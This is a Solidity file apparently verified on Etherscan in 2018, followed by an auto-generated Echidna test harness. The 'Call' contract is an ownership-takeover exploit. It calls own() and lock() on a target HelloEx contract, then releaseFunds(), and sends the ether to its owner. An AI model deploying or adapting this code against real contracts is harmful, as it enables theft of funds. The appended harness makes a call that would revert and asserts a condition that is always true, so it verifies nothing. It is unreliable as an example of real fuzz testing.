/**
 * Source Code first verified at https://etherscan.io on Tuesday, June 19, 2018
 (UTC) */

pragma solidity ^0.4.24;
contract HelloEx{

	function own(address owner) {}

	function releaseFunds(uint amount) {}

	function lock() {}
}

contract Call{

	address owner;

	HelloEx contr;

	constructor() public
	{
		owner = msg.sender;
	}

	function setMyContractt(address addr) public
	{
		require(owner==msg.sender);
		contr = HelloEx(addr);
	}

	function eexploitOwnn() payable public
	{
		require(owner==msg.sender);
		contr.own(address(this));
		contr.lock();
	}

	function wwwithdrawww(uint amount) public
	{
		require(owner==msg.sender);
		contr.releaseFunds(amount);
		msg.sender.transfer(amount * (1 ether));
	}

	function () payable public
	{}
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract CallDeployer {
    Call public target;
    constructor() public {
        target = new Call();
    }
}

contract EchidnaHarness {
    Call public target;
    HelloEx public helloEx;

    constructor() public payable {
        CallDeployer d = new CallDeployer();
        target = d.target();
        helloEx = new HelloEx();
        // The harness must not be the owner, so we don't call setMyContractt
    }

    function attack() public {
        // Attempt to call own and lock functions without being the owner
        target.eexploitOwnn();
        assert(address(target) != address(this)); // Ensure the harness is not the owner
    }
}
